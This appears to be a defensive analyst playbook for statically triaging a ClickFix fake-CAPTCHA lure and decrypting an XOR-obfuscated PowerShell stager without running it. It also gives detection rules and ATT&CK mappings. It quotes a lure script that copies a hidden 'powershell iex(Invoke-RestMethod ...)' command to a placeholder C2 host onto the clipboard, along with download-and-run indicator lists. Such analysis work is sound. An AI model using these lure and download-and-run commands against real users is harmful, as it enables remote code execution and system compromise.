# ClickFix Lure & XOR-Obfuscated PowerShell Stager — Static Analysis Playbook

A reusable workflow for triaging a "ClickFix" (fake CAPTCHA / fake browser check) lure and statically recovering the payload of a PowerShell stager that hides its second stage behind Base64 + repeating-key XOR. **Nothing in this workflow executes attacker code.**

> All hostnames, keys, and payload strings below are placeholders. No live samples are included in this repository.

---

## 1. Threat Overview

ClickFix is a social-engineering technique: a page mimics a CDN/browser "Verify you are human" check. Clicking the checkbox silently writes a command to the clipboard, and the page then tells the victim to press:

1. `Win + R` (Run dialog)
2. `Ctrl + V` (paste the attacker's command)
3. `Enter` (execute it)

The victim runs the attacker's command by hand, so no exploit and no download prompt is needed. This gets past many browser and email controls.

**Typical kill chain**

```
Fake check page ─► JS copies one-liner to clipboard ─► victim runs it via Win+R
   ─► powershell -w hidden iex(irm <stage-2 URL>)
   ─► stage-2 .ps1 pulls a key fragment from a "benign" resource (e.g. a CSS file)
   ─► XOR-decrypts an embedded Base64 blob ─► IEX (final payload)
```

---

## 2. Safe Handling Rules

- Work in an isolated analysis VM with networking disabled or sinkholed.
- Rename samples with a defanged extension (`.ps1.txt`, `.html.txt`) so a double-click can't run them.
- Read files with text tools only (`type`, `findstr`, `Get-Content`, an editor). **Never** open the lure in a browser outside a sandbox.
- During decoding, replace every `IEX` / `Invoke-Expression` / `iex` with output to the console or a file.
- Defang IOCs in notes: `hxxp://example[.]xyz/...`.

---

## 3. Stage 1 — The Lure Page (`index.html`)

Look for a click handler that calls `navigator.clipboard.writeText(...)`:

```html
<script>
  document.getElementById('verifyBtn').addEventListener('click', function (e) {
    e.preventDefault();
    const stager = 'powershell -w hidden -Command "iex (Invoke-RestMethod -Uri \'hxxp://<C2_HOST>/<STAGE2>.ps1\')"';
    navigator.clipboard.writeText(stager).then(() => { /* reveal Win+R instructions */ });
  });
</script>
```

**Indicators to extract**

| Indicator | Where to look |
|---|---|
| Clipboard write | `navigator.clipboard.writeText`, `document.execCommand('copy')` |
| Hidden PowerShell | `-w hidden`, `-WindowStyle Hidden`, `-nop`, `-enc` |
| Download-and-run | `iex`, `Invoke-RestMethod`/`irm`, `Invoke-WebRequest`/`iwr`, `DownloadString` |
| Stage-2 URL | The `-Uri` argument |
| Social-engineering text | "Win + R", "Ctrl + V", "Verify you are human" |

Quick sweep on Windows:

```cmd
findstr /i /n "clipboard writeText powershell iex Invoke-RestMethod" index.html
```

---

## 4. Stage 2 — The PowerShell Stager

### 4.1 Identify the structure

Common traits of this stager family:

- A fake progress bar (`Write-Progress` + `Start-Sleep`) to make it look legitimate.
- An XOR helper function, for example:

  ```powershell
  function Decode-Xor ($b64, $key) {
      $data = [Convert]::FromBase64String($b64)
      $k    = [Text.Encoding]::ASCII.GetBytes($key)
      $out  = New-Object Byte[] $data.Length
      for ($j = 0; $j -lt $data.Length; $j++) { $out[$j] = $data[$j] -bxor $k[$j % $k.Length] }
      [Text.Encoding]::ASCII.GetString($out)
  }
  ```

- A large Base64 blob (the encrypted payload).
- A **split key**: one fragment hard-coded in the script, the other fetched at runtime.
- A `try { ... IEX $decoded } catch { exit }` block, so it fails silently when the C2 is down.

### 4.2 Locate the key fragments

**Fragment A (embedded in the script).** Find the short Base64 variable that gets decoded and concatenated into the key:

```cmd
findstr /i /n "FromBase64String" stage2.ps1
findstr /i /n "<FRAGMENT_VAR_NAME>" stage2.ps1
```

**Fragment B (shipped in a "benign" resource).** The stager pulls it from a regex match on a remote file. Read the regex (for example `'x-content-hash:\s*([A-Za-z0-9+/=]+)'`) and grep the matching local copy:

```cmd
findstr /i "x-content-hash" style.css
```

This often turns up a CSS comment such as `/* x-content-hash: <BASE64_FRAGMENT_B> */`.

> **Tip:** Hiding key material in CSS comments, HTTP headers, image EXIF data, or DNS TXT records is common. Copy the stager's regex exactly when you search.

### 4.3 Reconstruct the key

Follow the script's concatenation order exactly, here `key = decode(A) + decode(B)`:

```powershell
$fragA = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<BASE64_FRAGMENT_A>'))
$fragB = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<BASE64_FRAGMENT_B>'))
$key   = $fragA + $fragB
"Key length: $($key.Length)"   # e.g. 8 bytes
```

### 4.4 Decrypt statically (no IEX)

```powershell
$blob = '<BASE64_ENCRYPTED_PAYLOAD>'
$data = [Convert]::FromBase64String($blob)
$k    = [Text.Encoding]::ASCII.GetBytes($key)
$out  = for ($i = 0; $i -lt $data.Length; $i++) { $data[$i] -bxor $k[$i % $k.Length] }
[Text.Encoding]::ASCII.GetString([byte[]]$out) | Out-File .\stage3_decoded.txt   # READ, don't run
```

Equivalent Python (`python -I` for isolation):

```python
import base64
key  = base64.b64decode("<BASE64_FRAGMENT_A>") + base64.b64decode("<BASE64_FRAGMENT_B>")
data = base64.b64decode("<BASE64_ENCRYPTED_PAYLOAD>")
print(bytes(b ^ key[i % len(key)] for i, b in enumerate(data)).decode(errors="replace"))
```

### 4.5 Review the output

- Read the decoded script **by eye**. Payloads can be built to slip past automated scrapers, using split strings, comments, or odd whitespace.
- If the output is itself encoded (Base64, `-EncodedCommand` UTF-16LE, gzip/Deflate), repeat the static decode for each layer.
- Record new IOCs: URLs, file paths, registry keys, scheduled tasks, mutexes.

---

## 5. Detection & Mitigation

| Control | Action |
|---|---|
| Endpoint | Alert on `explorer.exe ➜ powershell.exe` with `-w hidden` / `iex` / `irm`; log RunMRU writes (`HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`) |
| PowerShell logging | Turn on Script Block Logging (Event ID 4104) and Module Logging; AMSI sees the decrypted stage-3 script before it runs |
| Policy | Constrained Language Mode / WDAC for standard users; disable the Run dialog through GPO where it's practical |
| Network | Block newly registered domains and lookalike "browser-update"/"cdn" domains; inspect for `irm`/`iwr` user agents |
| User awareness | **No real CAPTCHA ever asks you to press Win+R and paste something.** |

**MITRE ATT&CK:** T1204.004 (User Execution: Malicious Copy and Paste), T1059.001 (PowerShell), T1027 (Obfuscated Files or Information), T1140 (Deobfuscate/Decode Files or Information), T1105 (Ingress Tool Transfer).

---

## 6. Analyst Checklist

- [ ] Samples defanged and isolated
- [ ] Clipboard payload pulled from the lure HTML/JS
- [ ] Stage-2 URL and C2 host recorded (defanged)
- [ ] XOR routine, blob, and key-building logic found
- [ ] Every key fragment located (script + side-channel resource)
- [ ] Payload decrypted statically, with `IEX` removed
- [ ] Decoded output read by eye; further layers peeled
- [ ] IOCs and ATT&CK mapping written up
